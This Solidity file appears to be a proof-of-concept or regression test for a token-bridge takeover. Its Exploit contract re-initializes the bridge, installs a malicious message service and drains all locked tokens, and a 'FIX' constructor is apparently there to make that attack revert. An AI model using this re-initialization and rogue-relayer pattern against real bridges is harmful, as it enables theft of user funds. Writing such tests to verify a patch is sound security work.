// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
contract Token { mapping(address=>uint256) public balanceOf; function mint(address a,uint v) external {balanceOf[a]+=v;} function transfer(address a,uint v) external {balanceOf[msg.sender]-=v; balanceOf[a]+=v;} }
contract TokenBridge {
    bool public initialized; address public admin; address public messageService;
    address public constant LINEA_ADMIN = address(0x11EA); constructor() { initialized = true; admin = LINEA_ADMIN; } // FIX: TokenBridgeBase inherits Initializable again, so the flag is read from slot 0, where the live bridge's original initialization (by Linea's admin) is kept.
    function initialize(address _admin) external {
        require(!initialized, "initialized");
        initialized = true; // never reached on the live bridge: its preserved flag makes line 8 revert for every caller.
        admin = _admin;
    }
    function setMessageService(address service) external { require(msg.sender==admin); messageService=service; }
    function completeBridging(address token,uint amount,address recipient,uint256,bytes calldata) external { require(msg.sender==messageService); Token(token).transfer(recipient,amount); }
}
contract MaliciousMessageService { address public immutable attacker; constructor(address a){attacker=a;} function drain(TokenBridge b,address t,uint a) external { b.completeBridging(t,a,attacker,1,""); } }
contract Exploit {
 Token public token; TokenBridge public bridge; uint public constant LOCKED=1000;
 constructor(){token=new Token(); bridge=new TokenBridge();}
 function run() external { token.mint(address(bridge),LOCKED); bridge.initialize(address(this)); MaliciousMessageService service=new MaliciousMessageService(address(this)); bridge.setMessageService(address(service)); service.drain(bridge,address(token),LOCKED); require(token.balanceOf(address(this))==LOCKED,"drain failed"); require(token.balanceOf(address(bridge))==0,"bridge retains tokens"); }
}
